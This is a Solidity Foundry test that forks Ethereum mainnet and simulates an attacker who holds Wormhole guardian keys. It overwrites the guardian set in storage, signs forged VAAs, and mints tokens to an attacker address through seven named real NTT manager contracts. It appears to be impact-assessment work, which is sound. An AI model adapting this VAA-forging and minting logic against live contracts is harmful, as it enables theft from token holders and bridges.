// SPDX-License-Identifier: MIT
// Forked at block 26,740,000 for #6611 (Wormhole NTT minters), by CPerezz:helper-01a2b9b9.
// Run: RPC=<archive node> forge test -vv --match-contract NttMinters (via_ir = true, optimizer = true, evm_version = cancun)
//
// An NTT manager in burning mode mints when its Wormhole transceiver hands it a transfer from a peer chain. The transceiver
// takes what Wormhole's core bridge verifies: a quorum of the current guardian set's ECDSA signatures. The test stands in for
// an attacker who derived those keys by writing test-key addresses into the current guardian set's storage (slot 2 mapping,
// as Wormhole's Setters do), then signs a VAA from the peer transceiver with them. Everything else is the chain's own state.
pragma solidity ^0.8.4;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32);
    function addr(uint256) external returns (address);
    function store(address, bytes32, bytes32) external;
    function load(address, bytes32) external view returns (bytes32);
}
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
struct GS { address[] keys; uint32 expirationTime; }
interface Core { function getCurrentGuardianSetIndex() external view returns (uint32); function getGuardianSet(uint32) external view returns (GS memory); }
interface Xcv { function wormhole() external view returns (address); function getWormholePeer(uint16) external view returns (bytes32); function receiveMessage(bytes calldata) external; }
interface Mgr { function token() external view returns (address); function chainId() external view returns (uint16); function getTransceivers() external view returns (address[] memory); function getPeer(uint16) external view returns (bytes32, uint8); }

contract NttMinters {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string k, uint256 v); event log_named_bytes(string k, bytes v); event log(string m);
    address constant ME = address(0xC0FFEE77);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }

    // Write test keys over the current guardian set; returns the keys and the quorum.
    function takeOver(Core w) internal returns (uint256[] memory ks, uint256 q) {
        uint32 gi = w.getCurrentGuardianSetIndex(); address[] memory gs = w.getGuardianSet(gi).keys;
        bytes32 base = keccak256(abi.encode(keccak256(abi.encode(uint256(gi), uint256(2)))));
        ks = new uint256[](gs.length);
        for (uint256 i; i < gs.length; i++) { ks[i] = uint256(keccak256(abi.encode("pq-guardian", i))); vm.store(address(w), bytes32(uint256(base) + i), bytes32(uint256(uint160(vm.addr(ks[i]))))); }
        address[] memory ng = w.getGuardianSet(gi).keys; for (uint256 i; i < ng.length; i++) require(ng[i] == vm.addr(ks[i]), "takeover");
        q = gs.length * 2 / 3 + 1; emit log_named_uint("guardians", gs.length); emit log_named_uint("quorum", q);
    }

    function vaa(uint32 gi, uint256[] memory ks, uint256 nSig, bytes memory body) internal returns (bytes memory v) {
        bytes32 h = keccak256(abi.encodePacked(keccak256(body)));
        v = abi.encodePacked(uint8(1), gi, uint8(nSig));
        for (uint256 i; i < nSig; i++) { (uint8 sv, bytes32 r, bytes32 s) = vm.sign(ks[i], h); v = abi.encodePacked(v, uint8(i), r, s, uint8(sv - 27)); }
        v = abi.encodePacked(v, body);
    }

    // A transfer of `amount` (trimmed to 8 decimals) to ME from `src`, as the peer manager's transceiver would send it.
    function forge(address mgr, uint16 src, uint256 amount, bool short_) internal returns (bool ok, uint256 got) {
        Xcv x = Xcv(Mgr(mgr).getTransceivers()[0]); Core w = Core(x.wormhole()); T t = T(Mgr(mgr).token());
        (bytes32 peerMgr,) = Mgr(mgr).getPeer(src); bytes32 peerX = x.getWormholePeer(src); require(peerMgr != 0 && peerX != 0, "no peer");
        uint8 td = t.decimals() > 8 ? 8 : t.decimals(); uint64 amt = uint64(amount / 10 ** (t.decimals() - td));
        bytes memory ntt = abi.encodePacked(bytes4(0x994E5454), td, amt, bytes32(uint256(uint160(address(t)))), bytes32(uint256(uint160(ME))), Mgr(mgr).chainId());
        bytes memory mm = abi.encodePacked(keccak256(abi.encode("pq", short_)), bytes32(uint256(uint160(ME))), uint16(ntt.length), ntt);
        bytes memory tm = abi.encodePacked(bytes4(0x9945FF10), peerMgr, bytes32(uint256(uint160(mgr))), uint16(mm.length), mm, uint16(0));
        bytes memory body = abi.encodePacked(uint32(block.timestamp), uint32(0), src, peerX, uint64(uint256(keccak256(abi.encode(short_))) % 1e12), uint8(1), tm);
        (uint256[] memory ks, uint256 q) = takeOver(w);
        bytes memory v = vaa(w.getCurrentGuardianSetIndex(), ks, short_ ? q - 1 : q, body);
        uint256 b = t.balanceOf(ME); bytes memory e; (ok, e) = address(x).call(abi.encodeCall(Xcv.receiveMessage, (v)));
        if (!ok) emit log_named_bytes("delivery refused", e);
        got = t.balanceOf(ME) - b;
    }

    // The amount: the supply, or less where the token's cap, the manager's inbound capacity (above it a transfer waits in a
    // queue) or the 8-decimal trimmed amount (a uint64) allow less.
    function amountFor(address mgr, uint16 src) internal returns (uint256 want) {
        T t = T(Mgr(mgr).token()); uint256 s = t.totalSupply(); want = s;
        (bool hc, bytes memory cr) = address(t).staticcall(abi.encodeWithSignature("cap()"));
        if (hc && cr.length == 32) { uint256 c = abi.decode(cr, (uint256)); emit log_named_uint("token's own cap, whole tokens", c / 10 ** t.decimals()); if (c - s < want) want = c - s; }
        (bool hq, bytes memory qr) = mgr.staticcall(abi.encodeWithSignature("getCurrentInboundCapacity(uint16)", src));
        if (hq && qr.length == 32) { uint256 q = abi.decode(qr, (uint256)); emit log_named_uint("inbound capacity now, whole tokens", q / 10 ** t.decimals()); if (q < want) want = q; }
        uint256 td = t.decimals() > 8 ? 8 : t.decimals(); uint256 most = uint256(type(uint64).max) * 10 ** (t.decimals() - td); if (most < want) want = most;
    }

    function run(address mgr, uint16 src) internal {
        T t = T(Mgr(mgr).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals());
        uint256 want = amountFor(mgr, src);
        (bool ok1, uint256 g1) = forge(mgr, src, want, true); require(!ok1 && g1 == 0, "one signature short passed"); emit log("one signature short: refused");
        (bool ok2, uint256 g) = forge(mgr, src, want, false); require(ok2 && g > 0, "forged delivery failed");
        emit log_named_uint("forger got, whole tokens", g / 10 ** t.decimals()); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s);
    }

    function test_164be303() public { run(0x164Be303480f542336bE0bBe0432A13b85e6FD1b, 30); } // WCT, from Base (Wormhole chain 30)
    function test_e334fe70() public { run(0xE334fe70a1049a9759d72676CE745FF7dA7a04cB, 59); } // CTC, from Wormhole chain 59
    function test_13916d0d() public { run(0x13916D0daB357DCBAa1600b594d62C641840686A, 30); } // MEZO, from Base
    function test_3c100d5a() public { run(0x3c100D5AfB0dDb41aC0D1e374040B8255b38f78a, 30); } // ASSDAQ, from Base
    function test_d56541b7() public { run(0xD56541B73402519Ffc6CA32596ed2A1179752184, 1); } // QBIO, from Solana
    function test_fd159675() public { run(0xfd1596754ca56f32C7A170861bC402A22455dDBb, 1); } // KEKE, from Solana
    function test_433b9580() public { run(0x433b9580954818D27cD4BC89D3614Bb703562a69, 24); } // FASH, from Optimism
}
